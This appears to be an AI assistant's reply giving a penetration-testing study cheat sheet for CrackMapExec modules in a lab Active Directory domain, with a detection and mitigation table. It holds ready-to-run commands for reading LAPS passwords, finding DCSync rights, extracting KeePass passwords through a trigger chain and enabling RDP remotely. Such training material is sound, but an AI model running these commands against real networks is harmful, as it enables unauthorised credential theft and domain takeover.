

---

### 📋 Part 2: The Cheat Sheet

`
---
tags:
  - cpts
  - penetration-testing
  - "Active Directory"
  - "CrackMapExec"
  - "Post-Exploitation"
date: "2026-09-06"
status: complete
difficulty: intermediate
---

# Popular CrackMapExec Modules (LDAP & SMB)

> **🎯 Objective:** Leverage built-in CME modules to perform advanced Active Directory enumeration, network mapping, and targeted exploitation (like KeePass extraction and RDP manipulation).

---

## 📋 Overview

CrackMapExec features over 50 modules that extend its core functionality. This section focuses on high-yield LDAP modules for domain-wide reconnaissance and SMB modules for host-level discovery and exploitation.

**Key Concepts:**
- AD DNS Enumeration (`get-network`)
- LAPS & MAQ Discovery
- DACL Analysis for DCSync Rights (`daclread`)
- Multi-homed Host Detection (`get_netconnections`, `ioxidresolver`)
- KeePass Trigger Exploitation Chain

---

## 🔍 Phase 1: LDAP Enumeration Modules

> [!WARNING] FQDN Requirement
> All LDAP modules require the target to be specified by its **FQDN** (e.g., `dc01.inlanefreight.htb`), not an IP address.

### 1. Network & Account Discovery
```bash
# Dump AD Integrated DNS records (IPs and FQDNs)
nxc ldap dc01.inlanefreight.htb -u <user> -p '<pass>' -M get-network -o ALL=true

# Retrieve LAPS passwords for all computers the user can read
nxc ldap dc01.inlanefreight.htb -u <user> -p '<pass>' -M laps

# Retrieve LAPS password for a specific computer (supports wildcards like WIN-*)
nxc ldap dc01.inlanefreight.htb -u <user> -p '<pass>' -M laps -o COMPUTER=WIN-*

# Check Machine Account Quota (crucial for RBCD attacks)
nxc ldap dc01.inlanefreight.htb -u <user> -p '<pass>' -M maq
```

### 2. DACL Analysis (Finding DCSync Rights)
```bash
# Read all ACEs for a specific user
nxc ldap dc01.inlanefreight.htb -u <user> -p '<pass>' -M daclread -o TARGET=<username> ACTION=read

# Find ALL principals (users/groups) that have DCSync rights on the domain
nxc ldap dc01.inlanefreight.htb -u <user> -p '<pass>' -M daclread -o TARGET_DN="DC=inlanefreight,DC=htb" ACTION=read RIGHTS=DCSync
```

---

## 💥 Phase 2: SMB Enumeration & Exploitation Modules

### 1. Hidden Network Interface Detection
```bash
# Method A: WMI-based (Finds IPv4, IPv6, and secondary IPs) - Requires Admin
nxc smb <target> -u <user> -p '<pass>' -M get_netconnections

# Method B: RPC-based (Finds IPv4 only, slightly stealthier) - Requires Admin
nxc smb <target> -u <user> -p '<pass>' -M ioxidresolver
```

### 2. KeePass Credential Extraction Chain
*⚠️ OPSEC Warning: This module writes to disk and restarts processes. Not OPSEC safe.*

Instead of running 4 separate commands, use the `ACTION=ALL` shortcut to automate the entire attack chain (Add Trigger → Restart Process → Poll for Export → Clean Up → Extract Passwords).

```bash
# Execute the full KeePass extraction chain
nxc smb <target> -u <user> -p '<pass>' -M keepass_trigger -o ACTION=ALL KEEPASS_CONFIG_PATH=C:/Users/<user>/AppData/Roaming/KeePass/KeePass.config.xml
```
*Note: If the automated extraction fails to print the password, manually inspect the downloaded file at `/tmp/export.xml`.*

### 3. Remote Service Manipulation
```bash
# Enable RDP on the target machine
nxc smb <target> -u <user> -p '<pass>' -M rdp -o ACTION=enable

# Disable RDP on the target machine (cleanup)
nxc smb <target> -u <user> -p '<pass>' -M rdp -o ACTION=disable
```

---

## 🗺️ Exam Mental Model

```text
Got Domain User? -> Check MAQ (-M maq) & LAPS (-M laps) -> Map DNS (-M get-network).
Got Local Admin? -> Check for hidden NICs (-M get_netconnections) -> Hunt KeePass (-M keepass_trigger ACTION=ALL) -> Enable RDP (-M rdp).
Suspect Privilege Escalation? -> Check DCSync rights (-M daclread RIGHTS=DCSync).
```

> [!SUCCESS] Module Rule of Thumb
> Always run `-M daclread` with `RIGHTS=DCSync` against the domain root early in an engagement. Finding a non-admin user with DCSync rights is a critical, domain-compromising finding.

---

## 🛡️ Defensive Perspective

| Attack / Activity | Detection | Mitigation |
|---|---|---|
| KeePass Trigger Modification | File Integrity Monitoring (FIM) alerting on changes to `KeePass.config.xml` or new files in `C:\Users\Public\`. | Restrict write access to AppData folders. Monitor for unusual child processes of `KeePass.exe`. |
| DCSync Rights Abuse | Event ID 4662 (Object Access) for `DS-Replication-Get-Changes` by non-DC accounts. | Regularly audit DACLs on the domain root. Remove unnecessary DCSync privileges. |
| LAPS Enumeration | Unusual LDAP queries requesting the `ms-Mcs-AdmPwd` attribute from non-privileged accounts. | Strictly limit LAPS read permissions to dedicated break-glass or helpdesk accounts. |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. LDAP modules **require an FQDN**, not an IP address.
> 2. `get_netconnections` (WMI) finds IPv6/secondary IPs; `ioxidresolver` (RPC) does not.
> 3. The `keepass_trigger` module can be run end-to-end using `-o ACTION=ALL`.
> 4. Use `daclread` with `TARGET_DN="DC=domain,DC=local"` and `RIGHTS=DCSync` to find hidden domain replication rights.
> 5. Always check `maq` (Machine Account Quota) when planning Resource-Based Constrained Delegation (RBCD) attacks.

---

## 🔗 Related Topics

- [[Active Directory: Resource-Based Constrained Delegation (RBCD)]]
- [[Post-Exploitation: KeePass Extraction Techniques]]
- [[Active Directory: DCSync & Replication Attacks]]
- [[CrackMapExec: Vulnerability Scan Modules (Zerologon, PetitPotam, etc.)]]

---

## 🧪 Practice

- [ ] Use `-M get-network -o ALL=true` to map internal DNS records.
- [ ] Attempt to retrieve LAPS passwords using `-M laps`.
- [ ] Query the domain root using `-M daclread` to identify all accounts with `DCSync` rights.
- [ ] Use `-M get_netconnections` and `-M ioxidresolver` on a multi-homed target and compare the outputs.
- [ ] Simulate the KeePass attack chain using `-M keepass_trigger -o ACTION=ALL` (in a controlled lab environment).
```

Let me know if you are ready to move on to the **Vulnerability Scan Modules** (like Zerologon, PetitPotam, and MS17-010), or if you want to dive deeper into how the KeePass trigger mechanism works under the hood!